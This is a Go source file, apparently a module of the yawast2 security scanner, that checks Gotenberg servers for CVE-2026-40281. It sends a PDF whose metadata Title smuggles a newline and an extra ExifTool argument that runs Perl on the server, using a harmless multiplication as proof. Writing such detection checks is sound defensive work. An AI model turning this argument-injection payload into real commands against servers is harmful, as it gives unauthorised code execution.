package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Gotenberg{}) }

const ruleGotenbergExiftool = "app.gotenberg.cve-2026-40281"

// gotenbergPDF is a one-page PDF, empty, the smallest ExifTool reads.
const gotenbergPDF = "%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n" +
	"<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 10 10] >>\n" +
	"endobj\nxref\n0 4\n0000000000 65535 f \n0000000009 00000 n \n0000000058 00000 n \n" +
	"0000000115 00000 n \ntrailer\n<< /Size 4 /Root 1 0 R >>\nstartxref\n" +
	"184\n%%EOF\n"

// Gotenberg checks Gotenberg (a document conversion API, no authentication
// as it ships) for CVE-2026-40281 (through 8.30.1): the metadata write
// passes each value to ExifTool as a line of its arguments, newlines
// included, so a value adds arguments of its own, and ExifTool's
// ${TAG;expression} runs Perl. Anyone runs commands on the server.
//
// On Gotenberg (its /health or /version), it writes a PDF's metadata with
// a Title of "yw", a newline, and -Title<${PDFVersion;$_="yawast".(a*b)}
// for random a and b: the PDF returned with yawast<the product> as its
// title means the added argument ran its Perl, which multiplied. Nothing
// is stored (Gotenberg keeps no files). 8.31.0 refuses the value.
type Gotenberg struct{}

func (Gotenberg) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gotenberg",
		Name: "Gotenberg ExifTool argument injection (CVE-2026-40281)",
		Description: "On Gotenberg, writes a PDF's metadata with a value whose newline adds an ExifTool argument that " +
			"runs Perl multiplying two random numbers: the product in the returned PDF means anyone runs commands. Nothing is stored.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gotenberg", "go", "rce", "injection"},
		Rules:         []string{ruleGotenbergExiftool},
	}
}

func (Gotenberg) Run(ctx context.Context, env *engine.Env) error {
	health, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/health"}).String())
	if err != nil || health.Response.StatusCode != http.StatusOK {
		return nil
	}
	var h struct {
		Status  string                     `json:"status"`
		Details map[string]json.RawMessage `json:"details"`
	}
	if json.Unmarshal(health.Body, &h) != nil || h.Status == "" {
		return nil
	}
	_, chromium := h.Details["chromium"]
	_, office := h.Details["libreoffice"]
	if !chromium && !office {
		return nil // not Gotenberg's health
	}
	a, b := inject.Number(1000, 9999), inject.Number(1000, 9999)
	product := "yawast" + strconv.Itoa(a*b)
	value := fmt.Sprintf("yw\n-Title<${PDFVersion;$_=\"yawast\".(%d*%d)}", a, b)
	meta, _ := json.Marshal(map[string]string{"Title": value})
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	hd := make(textproto.MIMEHeader)
	hd.Set("Content-Disposition", `form-data; name="files"; filename="yawast.pdf"`)
	hd.Set("Content-Type", "application/pdf")
	part, err := mw.CreatePart(hd)
	if err != nil {
		return nil
	}
	_, _ = part.Write([]byte(gotenbergPDF))
	_ = mw.WriteField("metadata", string(meta))
	_ = mw.Close()
	write := env.Target.ResolveReference(&url.URL{Path: "/forms/pdfengines/metadata/write"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, write, &body)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", mw.FormDataContentType())
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !strings.Contains(string(ex.Body), product) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = string(meta)
	ev.Highlight = product
	ev.Related = append(ev.Related, health.Exchange("Gotenberg's /health"))
	ev.Data = map[string]string{"product": product,
		"shown": fmt.Sprintf("a Title holding a newline and -Title<${PDFVersion;$_=\"yawast\".(%d*%d)} came back as %s: "+
			"the newline added an ExifTool argument, and its Perl ran", a, b, product)}
	env.Emit(finding.Finding{RuleID: ruleGotenbergExiftool, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: write, Method: http.MethodPost, Parameter: "metadata", ParameterIn: "body-multipart"},
		Evidence: ev})
	return nil
}
